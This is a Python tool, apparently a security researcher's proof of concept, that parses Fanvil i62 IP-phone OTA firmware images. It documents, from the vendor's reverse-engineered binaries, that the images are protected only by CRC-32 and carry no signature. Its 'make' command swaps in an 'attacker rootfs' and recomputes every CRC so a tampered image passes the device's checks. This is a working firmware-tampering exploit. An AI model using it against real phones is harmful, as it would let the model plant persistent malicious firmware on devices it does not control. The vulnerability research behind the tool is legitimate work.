#!/usr/bin/env python3
"""Fanvil '.z' OTA image helper for B16-15 (Fanvil i62, V0.2.2-2.12.56-2524-D0.29.0, /etc/product 3941).

Everything the device checks inside an image is a plain, key-less CRC-32 (verified against the firmware's own
/lib/libota.so, sha256 c0c54813...; ota_crc32_noinv @0x6478 = reflected CRC-32, poly 0xEDB88320,
init 0xFFFFFFFF, NO final xor):

  0x000  16 B  magic "+<_>)<(>*<&>^<%>"      ota-upgrade-cgi basePacketHeaderCheck @0x10d74: memcmp(16)
  0x02c   4 B  BE length = file length - 0x40 (not checked by libota)
  0x03c   4 B  product id "3941"             compared with /etc/product ("1001"/"1002" skip the check)
  0x040   4 B  "BINN"                        CGI memcmp @0x11bac; 0x40..0x60 = material-version nibbles
  0x050   4 B  BE length = file length - 0x60 (not checked by libota)
  0x060  12 B  TypeHdr {magic=0x7d9f8001, type=0, crc32}
                ota_isValidTypeHdr @0x4ccc: magic, ota_CrcTypeHdr(hdr) == hdr[8], type == 0
                ota_CrcTypeHdr @0x64ec = crc32_noinv(0xffffffff, hdr, 8) over the dword-byte-swapped header
                (ota_ntoh_TypeHdr runs first)                          -> crc32_noinv(bswap(hdr[0:8]))
  0x06c  0x108  BinHdr = 11 x {crc32, size, id} BE (terminator {0xffffffff, 0, 11}), date @+0x84,
                header crc @+0x104  ota_ProgramBin @0x5892: ota_CrcBinHdr(hdr) == hdr[0x104]
                ota_CrcBinHdr @0x64ec+0x60 = crc32_noinv over the first 0x104 bytes after ota_ntoh_BinHdr
                (which swaps the 11 entry words only)                 -> crc32_noinv(bswap(entries) + rest)
  0x174  payload entries back to back: id1 kernel uImage, id3 rootfs, id5 customer, id6 nvrservice (mounted /config)
                (names = libota default OtaRegister map, read back with otaGetPartMap(); SquashFS xz for id 3/5/6)
                entry.crc = crc32_noinv(payload); compared by ota_ProgramBin @0x5b9c after ota_ProgramImage
                has already pwrite()n the bytes to /dev/mtdN

crc32_noinv(data) = zlib.crc32(data) ^ 0xFFFFFFFF.  There is no signature, MAC or key anywhere in the image.

usage:
  craft.py info <file.z>                          every stored CRC32 field against the bytes
  craft.py make <vendor.z> <outdir> <replacement-rootfs.squashfs>
                writes t1_vendor.z, t2_tampered_stale_crc.z, t3_tampered_restamped.z
"""
import hashlib
import os
import struct
import sys
import zlib

MAGIC = b'+<_>)<(>*<&>^<%>'
TYPE, BIN, DATA = 0x60, 0x6c, 0x174
ROOTFS_ID = 3
noinv = lambda b: zlib.crc32(b) ^ 0xFFFFFFFF
bswap = lambda b: b''.join(b[i:i + 4][::-1] for i in range(0, len(b), 4))


def entries(d):
    out, off = [], DATA
    for i in range(11):
        crc, size, nid = struct.unpack('>III', d[BIN + 12 * i: BIN + 12 * i + 12])
        if size == 0:
            break
        out.append((i, off, size, crc, nid))
        off += size
    return out


def fields(d):
    """All CRC32 fields as (name, file offset of the field, expected value)."""
    res = [('TypeHdr.crc', TYPE + 8, noinv(bswap(d[TYPE:TYPE + 8]))),
           ('BinHdr.crc', BIN + 0x104, noinv(bswap(d[BIN:BIN + 11 * 12]) + d[BIN + 11 * 12:BIN + 0x104]))]
    for i, off, size, crc, nid in entries(d):
        res.append(('entry%d(id %d).crc' % (i, nid), BIN + 12 * i, noinv(d[off:off + size])))
    return res


def restamp(d):
    """Recompute every CRC32 the device checks.  Entry CRCs first: they sit inside the 0x104 bytes
    covered by the BinHdr CRC."""
    d = bytearray(d)
    for name, at, val in fields(d):
        if name.startswith('entry'):
            struct.pack_into('>I', d, at, val)
    for name, at, val in fields(d):
        if not name.startswith('entry'):
            struct.pack_into('>I', d, at, val)
    return bytes(d)


def info(path):
    d = open(path, 'rb').read()
    ok = d[0:16] == MAGIC
    print('file          %s (%d bytes)' % (os.path.basename(path), len(d)))
    print('sha256        %s' % hashlib.sha256(d).hexdigest())
    print('magic         %r  product id @0x3c=%r  type @0x40=%r' % (d[0:16], d[0x3c:0x40], d[0x40:0x44]))
    for name, at, val in fields(d):
        st = struct.unpack('>I', d[at:at + 4])[0]
        ok &= st == val
        print('  %-18s stored=%08x  computed=%08x  %s' % (name, st, val, 'OK' if st == val else 'MISMATCH'))
    for i, off, size, crc, nid in entries(d):
        print('  entry%d id=%-2d off=0x%08x size=0x%08x first4=%r' % (i, nid, off, size, d[off:off + 4]))
    print('RESULT: %s' % ('every CRC32 field matches' if ok else 'CHECK FAILED (magic or CRC32)'))
    return ok


def make(src, outdir, new_rootfs):
    os.makedirs(outdir, exist_ok=True)
    orig = open(src, 'rb').read()
    assert orig[0:16] == MAGIC and restamp(orig) == orig, 'vendor image does not round-trip'
    ent = [e for e in entries(orig) if e[4] == ROOTFS_ID][0]
    _, off, size, _, _ = ent
    new = open(new_rootfs, 'rb').read()
    assert new[:4] == b'hsqs' and len(new) <= size, (len(new), size)
    t = bytearray(orig)
    t[off:off + size] = new + b'\0' * (size - len(new))      # same entry size, same file length
    t = bytes(t)
    files = {'t1_vendor.z': orig,                             # untouched vendor image
             't2_tampered_stale_crc.z': t,                    # attacker rootfs, CRC32 fields left as shipped
             't3_tampered_restamped.z': restamp(t)}           # attacker rootfs, CRC32 fields recomputed
    for name, blob in files.items():
        with open(os.path.join(outdir, name), 'wb') as f:
            f.write(blob)
        diff = sum(1 for a, b in zip(orig, blob) if a != b) if len(orig) == len(blob) else -1
        print('%-28s %9d bytes  sha256=%s  bytes differing from vendor: %d' % (
            name, len(blob), hashlib.sha256(blob).hexdigest(), diff))
    print('restamp(vendor) == vendor:', restamp(orig) == orig)
    print('new rootfs SquashFS: %d bytes (vendor entry size %d)' % (len(new), size))


if __name__ == '__main__':
    if len(sys.argv) >= 3 and sys.argv[1] == 'info':
        sys.exit(0 if info(sys.argv[2]) else 1)
    elif len(sys.argv) >= 5 and sys.argv[1] == 'make':
        make(sys.argv[2], sys.argv[3], sys.argv[4])
    else:
        sys.exit(__doc__)
